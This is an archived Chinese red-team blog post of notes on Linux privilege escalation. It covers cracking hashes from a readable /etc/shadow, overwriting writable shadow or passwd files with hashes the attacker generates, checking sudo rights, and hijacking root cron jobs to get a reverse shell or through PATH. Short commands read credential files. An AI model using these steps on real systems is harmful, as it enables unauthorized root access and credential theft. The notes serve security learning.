---
title: 红队笔记之Linux提权
author: Kwansh_RL
blog_name: Kwansh_RL's blog
blog_url: https://3a0.top/
source_url: https://3a0.top/p/%E7%BA%A2%E9%98%9F%E7%AC%94%E8%AE%B0%E4%B9%8Blinux%E6%8F%90%E6%9D%83
published_at: '2025-11-16'
archived_at: '2027-01-01'
category: 10-ctf-writeups
tags:
- Cyberspace Security
- CTF
- Web Security
- AI Security
- Penetration Testing
- Offensive
- 靶机
summary: 何意味
license: 版权归原作者所有
content_hash: sha256:f3d3c8dd6f2c79fd5d8afefbeebee64f2cc83f8be04291a7eb9d6ea8e4099bdf
---

> **原文标题**：红队笔记之Linux提权
> **作者 / 博客**：Kwansh_RL（[Kwansh_RL's blog](https://3a0.top/)）
> **原文链接**：<https://3a0.top/p/%E7%BA%A2%E9%98%9F%E7%AC%94%E8%AE%B0%E4%B9%8Blinux%E6%8F%90%E6%9D%83>
> **发布日期**：2025-11-16 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## shadow和passwd文件利用

### 第一招:可读shadow文件利用

进行枚举

```bash
root@hkYlKHuBStjmCx:~# ls -liah /etc/shadow
16522 -rw-r----- 1 root shadow 635 Dec 18 09:45 /etc/shadow
```

发现可读

在旧版本中，密码均存储在/etc/passwd文件中，在新版Linux的环境下，/etc/passwd中不会存储密码有关数据，只会以一个x来表示:密码以hash值的形式存储在/etc/shadow文件中
/etc/passwd首行

```bash
root:x:0:0:root:/root:/usr/bin/zsh
```

/etc/passwd文件的密码hash存储样式

```bash
root:$5$FajNLQa0$Z/ZMlCLIPg7C2.c74JIx11vR2JjqREGfBH0TtFqcz/0:20440:0:99999:7:::
```

可以直接把我们想看的用户的用户名密码什么的直接过滤出来，然后进行爆破

```bash
root@hkYlKHuBStjmCx:~# cat /etc/shadow | grep ':\$'
root:$5$FajNLQa0$Z/ZMlCLIPg7C2.c74JIx11vR2JjqREGfBH0TtFqcz/0:20440:0:99999:7:::
```

使用john自动识别加密类型进行爆破即可

### 第二招:可写shadow文件利用

枚举发现可写，由于我们要对shadow文件进行操作，此处需要进行一个备份

```bash
cp /etc/shadow /tmp/shadow.bak
```

读取密码hash值，使用hash-identifier识别hash加密的类型

```bash
hash-identifier "$5$FajNLQa0$Z/ZMlCLIPg7C2.c74JIx11vR2JjqREGfBH0TtFqcz."
```

然后使用mkpasswd来生成对应加密类型的hash值

```bash
mkpasswd -m sha-512 KwanshAndTwansh
```

然后替换到shadow文件中，即可登录root

### 第三招:可写passwd文件利用提权

枚举发现passwd可写

备份passwd文件

```bash
cp /etc/passwd /tmp/passwd.bak
```

openssl生成新的密码hash

```bash
openssl passwd KwansgAndTwansh
```

然后编辑，用生成的hash换掉passwd中的占位符x，即可登录root

## sudo环境变量提权

这个很经典了

```bash
sudo -l
```

有的命令有读取任意文件或者提权的洞，可以通过提权全书查看
[提权全书](https://gtfobins.github.io/)

或者说利用预加载LD_PRELOAD(这个我还没学明白)

## 自动任务文件权限提权

检查自动任务

```bash
crontab -l

cat /etc/crontab
```

1. 检查确定定时执行的文件的权限，若是可写，那就很nice了，可以直接写入一些指令弹shell
   若定时任务为root权限执行的，弹回来的shell就是root的权限
2. 检查crontab中的PATH路径，若不是绝对路径，那么可以试试直接路径劫持

```bash
PATH=/home/user:/usr/local/sbin
```

然后本来可以写入的定时文件shell.sh是在/usr/local/sbin目录下，但是呢，定时任务执行的是没有绝对路径的shell.sh
根据定时任务中，会优先找PATH路径中靠前的路径的文件来执行，所以是自动将path中的路径都查找一下，找到了shell.sh就立刻执行，那么我们可以在家目录下写入shell.sh，那么就可以劫持路径
